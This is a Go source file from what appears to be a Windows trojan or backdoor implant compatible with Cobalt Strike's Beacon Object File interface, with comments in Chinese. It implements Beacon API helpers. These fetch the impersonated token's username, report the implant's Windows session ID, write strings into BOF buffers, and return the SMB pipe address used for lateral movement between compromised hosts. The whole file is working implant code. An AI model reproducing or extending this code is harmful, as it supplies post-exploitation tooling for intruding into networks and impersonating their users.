//go:build windows

package bof

import (
	"os"
	"syscall"
	"unsafe"

	"trojan_for_windows/config"
)

// 主机信息 Beacon API 的底层实现。
//
// 用户名取当前线程有效令牌身份：BeaconUseToken 或 0xB9 冒充后随之变化
// （secur32!GetUserNameExW 按调用线程解析令牌），与 CS getuid 语义一致；
// 会话 ID 与进程快照 v2 同源（kernel32!ProcessIdToSessionId）。

const (
	nameSamCompatible = 2
	cpUTF8            = 65001
)

var (
	modSecur32               = syscall.NewLazyDLL("secur32.dll")
	procGetUserNameExW       = modSecur32.NewProc("GetUserNameExW")
	procMultiByteToWideChar  = modKernel32.NewProc("MultiByteToWideChar")
	procProcessIdToSessionId = modKernel32.NewProc("ProcessIdToSessionId")
)

// writeCString 把 s 写进 BOF 提供的缓冲区：按 length 截断、补 NUL；
// 成功返回 1（TRUE），缓冲区非法或长度非正返回 0。
func writeCString(buf uintptr, length int32, s string) uintptr {
	if buf == 0 || length <= 0 {
		return 0
	}
	b := []byte(s)
	if max := int(length - 1); len(b) > max {
		b = b[:max]
	}
	dst := unsafe.Slice((*byte)(unsafe.Pointer(buf)), len(b)+1)
	copy(dst, b)
	dst[len(b)] = 0
	return 1
}

func beaconUserName() string {
	var buf [513]uint16
	size := uint32(len(buf))
	r, _, _ := procGetUserNameExW.Call(nameSamCompatible,
		uintptr(unsafe.Pointer(&buf[0])), uintptr(unsafe.Pointer(&size)))
	if r == 0 {
		return ""
	}
	return syscall.UTF16ToString(buf[:size])
}

// lateralPipeName 返回横向 SMB 叶子的管道地址。玄同没有 CS 那种常驻
// SMB Beacon 管道——管道只存在于叶子（config.LATERAL 由 builder 编译期
// 写入），直连后门返回 ok=false。
func lateralPipeName() (string, bool) {
	cfg := config.LATERAL
	if !cfg.Enabled || cfg.Transport != "smb" || cfg.Address == "" {
		return "", false
	}
	return cfg.Address, true
}

// currentSessionId 返回后门进程所在的 Windows 会话 ID；取不到返回 -1
// （BeaconGetSessionId 以 0xFFFFFFFF 呈现，BOF 侧应视为未知）。
func currentSessionId() int32 {
	var sid uint32
	r, _, _ := procProcessIdToSessionId.Call(uintptr(os.Getpid()), uintptr(unsafe.Pointer(&sid)))
	if r == 0 {
		return -1
	}
	return int32(sid)
}
